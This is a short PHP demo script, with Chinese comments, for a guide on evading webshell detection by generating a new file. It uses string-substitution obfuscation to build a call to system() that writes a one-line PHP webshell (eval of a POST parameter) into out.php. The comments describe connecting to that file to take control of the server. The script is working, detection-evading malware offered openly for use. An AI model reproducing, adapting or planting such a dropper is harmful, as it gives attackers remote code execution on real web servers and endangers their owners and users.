<?php
// Demo for Guide 3# Generating New Files | 手册 3# 生成新文件绕过
// 本PHP本身不执行命令，运行后在同目录混淆写入 out.php（一句话木马）
// 之后通过连接 out.php 获得 WebShell: POST AABYSS=<php_code>
$hahaha = strtr("abatme","me","em");      // $hahaha = abatem
$wahaha = strtr($hahaha,"ab","sy");       // $wahaha = system（高危函数）
$gogogo = strtr('echo "<?php evqrw$_yKST[AABYSS])?>" > ./out.php',"qrwxyK","al(_PO");
// $gogogo = 'echo "<?php eval(_POST[AABYSS])?>" > ./out.php'
$wahaha($gogogo);  // 将一句话木马内容写入同目录下的 out.php 中
echo "out.php generated.";
